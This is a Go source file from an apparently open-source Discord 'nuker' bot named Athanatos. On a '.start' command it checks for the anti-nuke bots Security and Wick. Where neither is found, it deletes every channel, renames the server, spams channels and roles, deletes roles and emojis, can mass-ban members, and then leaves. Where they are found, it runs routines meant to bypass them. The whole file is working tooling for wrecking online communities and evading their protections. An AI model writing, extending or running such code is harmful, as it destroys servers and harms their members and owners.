package commands

import (
	"Athanatos/core/bypass"
	"Athanatos/core/creating"
	"Athanatos/core/removing"
	"Athanatos/core/requests"
	"Athanatos/core/start_end"
	"Athanatos/core/utils"
	"fmt"
	"log"
	"os"
	"strconv"
	"sync"
	"time"

	"github.com/bwmarrin/discordgo"
)

var (
	usedCommands = make(map[string]int64)

	queue = make(chan string, 100)
	mutex = &sync.Mutex{}

	botList  = []string{"Security", "Wick"}
	CountBot int
)

func Start(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}

	OWNER_ID := os.Getenv("BOT_OWNER_ID")
	MASS_BAN := os.Getenv("MASS_BAN")
	MASSBAN, _ := strconv.ParseBool(MASS_BAN)
	NON_OWNERS_TO_NUKE := os.Getenv("NON_OWNERS_TO_NUKE")
	NON_OWNERS_TONUKE, _ := strconv.ParseBool(NON_OWNERS_TO_NUKE)

	CHANNELS_SPAM_CT, err := strconv.Atoi(os.Getenv("CHANNELS_SPAM_CT"))

	if err != nil {
		CHANNELS_SPAM_CT = 50
	}
	CHANNELS_SPAM_CT = utils.Clamp(CHANNELS_SPAM_CT)

	ROLES_SPAM_CT, err := strconv.Atoi(os.Getenv("ROLES_SPAM_CT"))

	if err != nil {
		ROLES_SPAM_CT = 50
	}
	ROLES_SPAM_CT = utils.Clamp(ROLES_SPAM_CT)

	if m.Content == ".start" {
		if m.Author.ID != OWNER_ID && !NON_OWNERS_TONUKE {
			fmt.Println("Non-owner attempted to use the bot: ", m.Author.ID)
			err := s.ChannelMessageDelete(m.ChannelID, m.ID)
			if err != nil {
				log.Println("Failed to delete message:", err)
			} else {
				s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
			}
			return
		}
		if usedCommands[m.GuildID]+100 >= time.Now().Unix() {
			s.ChannelMessageSend(
				m.ChannelID,
				"# Error!\n**This command has been used on this server in the past 100 seconds.**\nYou can try again in: "+strconv.FormatInt(100-(time.Now().Unix()-usedCommands[m.GuildID]), 10)+" seconds.",
			)
			return
		}

		usedCommands[m.GuildID] = time.Now().Unix()

		queue <- m.GuildID
		requests.HandleQueue(s)

		s.ChannelMessageDelete(m.ChannelID, m.ID)

		mutex.Lock()
		defer mutex.Unlock()

		botNicknames, err := bypass.GetBotNicks(s, m.GuildID)
		if err != nil {
			log.Fatal(err)
		}

		for _, nickname := range botNicknames {
			for _, botID := range botList {
				if nickname == botID {
					fmt.Println("Found ", nickname)
					CountBot++
				}
			}
		}

		if CountBot == 0 {
			fmt.Println("There are no antinuke bots. Nuking...")

			start_end.Logs(s, m)
			creating.GuildRename(s, m)

			wg.Add(1)
			go func() {
				defer wg.Done()
				channels, _ := s.GuildChannels(m.GuildID)
				creating.DeleteChannels(s, channels)
			}()
			wg.Wait()

			start_end.InviteCreate(s, m)

			user, _ := s.User("@me")

			for i := 0; i < CHANNELS_SPAM_CT; i++ {
				wg.Add(1)
				go func() {
					defer wg.Done()
					creating.TextSpam(s, m, wg, user.Username, discordgo.EndpointUserAvatar(user.ID, user.Avatar))
				}()
			}
			wg.Wait()

			wg.Add(1)
			go func() {
				defer wg.Done()
				creating.DeleteRoles(s, m)
			}()
			wg.Wait()

			creating.EditRoles(s, m)
			bypass.PhoneLock(m)

			for i := 0; i < ROLES_SPAM_CT; i++ {
				wg.Add(1)
				go func() {
					defer wg.Done()
					creating.RolesSpam(s, m)
				}()
			}
			wg.Wait()

			if MASSBAN {
				wg.Add(1)
				go func() {
					defer wg.Done()
					removing.MemberBan(s, m)
				}()
				wg.Wait()
			} else {
				fmt.Println("MASS_BAN is disabled, no mass ban initiated.")
			}

			wg.Add(1)
			go func() {
				defer wg.Done()
				removing.EmojiDelete(s, m)
			}()
			wg.Wait()

			start_end.Leave(s, m)
		} else {
			fmt.Println("There's ", CountBot, " antinuke bot(s) on the server.")

			start_end.Logs(s, m)
			bypass.PhoneLock(m)

			for i := 0; i < 50; i++ {
				wg.Add(1)
				go func() {
					defer wg.Done()
					bypass.BypassCommunity(s, m, wg)
				}()
			}

			time.Sleep(2 * time.Second)

			bypass.BypassSpam(s, m, wg)

			start_end.LogsAlert(s, m)
			start_end.Leave(s, m)
		}

		CountBot = 0
	} else {
		return
	}

}
